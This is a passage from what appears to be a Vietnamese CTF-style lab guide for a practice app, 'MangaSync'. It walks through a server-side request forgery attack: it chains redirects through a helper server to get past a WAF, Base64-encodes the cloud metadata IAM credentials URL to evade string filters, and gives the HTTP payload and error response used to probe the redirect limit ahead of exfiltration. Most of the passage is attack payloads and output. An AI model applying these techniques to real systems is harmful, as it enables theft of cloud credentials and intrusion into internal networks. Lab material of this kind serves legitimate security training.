
---

# CP2: Kỹ thuật Thám mã Logic (Logic Probing) & Xác định "Oracle"

## 1. Mục tiêu Kỹ thuật

Sau khi xác nhận hệ thống có bộ lọc WAF ngăn chặn các truy vấn trực tiếp đến IP nhạy cảm, chúng ta sẽ chuyển sang kỹ thuật **Redirect Loop** để "vượt rào".

Mục tiêu chính của Checkpoint này là xác định tham số **`MAXREDIRS`** của ứng dụng MangaSync thông qua cơ chế phản hồi lỗi (Error Oracle). Việc tìm ra giới hạn này giúp kẻ tấn công xác định được "khoảng an toàn" để thực hiện các bước nhảy (hops) mà không làm gãy kết nối giữa chừng.

---

## 2. Công cụ hỗ trợ: Partner Redirect Server

Máy chủ điều hướng (định danh tại `http://redirect-server:5000`) đóng vai trò là một "vùng đệm" trung gian để điều hướng yêu cầu từ `victim` quay ngược lại mạng nội bộ.

* **Tham số `to`**: Đích đến cuối cùng, hỗ trợ định dạng Base64 để che dấu dấu vết khỏi các bộ lọc URL đơn giản (Signature-based WAF).
* **Tham số `stopAt`**: Chỉ định tổng số bước nhảy mà máy chủ sẽ thực hiện trước khi trỏ về mục tiêu cuối cùng.
* **Mã trạng thái động**: Trả về các mã `30x` biến thiên để làm nhiễu các hệ thống giám sát hành vi.


> [!NOTE]
> **Tùy biến Môi trường Thực hành:** 
> * Bạn nên thay thế mã nguồn tại `redirect-server/app.py` bằng logic điều hướng cá nhân(trước khi dùng redirect-server mặc định) để tối ưu hóa kịch bản tấn công. Tuy nhiên, dịch vụ tùy chỉnh bắt buộc phải lắng nghe trên **port 5000** để đảm bảo tính nhất quán với cơ chế phân giải tên miền (DNS) đã được cấu hình sẵn trong hạ tầng mạng Docker nội bộ.

> * Các mã khai thác (Payload) mẫu trong hướng dẫn này được thiết kế tương thích tuyệt đối với máy chủ điều hướng(redirect-server) mặc định. Trong trường hợp bạn thực hiện thay đổi logic tại phía redirect-server, hãy lưu ý tinh chỉnh các tham số payload tương ứng để đảm bảo tính thực thi của kịch bản.

---

## 3. Quy trình Thực hiện Tấn công

### Bước 1: Mã hóa Target URL (Bypass WAF)
Để tránh bị phát hiện bởi cơ chế kiểm tra chuỗi (String matching) của WAF, địa chỉ IMDS được mã hóa sang **Base64 (URL Safe)**.

* **Mục tiêu**: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
* **Base64 Payload**: `aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy8=`

### Bước 2: Thăm dò Giới hạn Chuyển hướng (Probing MAXREDIRS)
Thực hiện gửi yêu cầu thăm dò thông qua tham số `return_url`. Kẻ tấn công sẽ thay đổi giá trị `stopAt` để tìm ra điểm ngưỡng mà tại đó hệ thống `victim` từ chối xử lý tiếp.

**Payload thực tế sử dụng:**
```http
GET /auth/callback?return_url=http%3a%2f%2fredirect-server%3a5000%2fredir%3fcount%3d0%26stopAt%3d12 HTTP/1.1
Host: localhost:5003
```

---

## 4. Kết quả Phân tích (Oracle Response)

Khi thực hiện thử nghiệm với giá trị `stopAt=12`, hệ thống MangaSync đạt tới ngưỡng giới hạn cấu hình và trả về trạng thái lỗi hệ thống. Đây chính là thông tin "Oracle" giúp chúng ta xác định ranh giới bảo mật.

**Phản hồi từ Server:**
```http
HTTP/1.1 508 Loop Detected
X-Powered-By: Express
Content-Type: application/json; charset=utf-8
Content-Length: 41
ETag: W/"29-70YUp6K1dl5BX/RUAn8SAfXNGrQ"
Date: Sun, 26 Apr 2026 03:32:05 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{"ok":false,"error":"too many redirects"}
```

> [!IMPORTANT]
> **Nhận định:** Qua thực nghiệm, chúng ta xác định được con số chính xác của giới hạn chuyển hướng tại đây là **12**.
> Để thực hiện việc trích xuất dữ liệu (Exfiltration) thành công ở các bước sau, tổng số bước nhảy thực hiện phải **nhỏ hơn 12**.

---


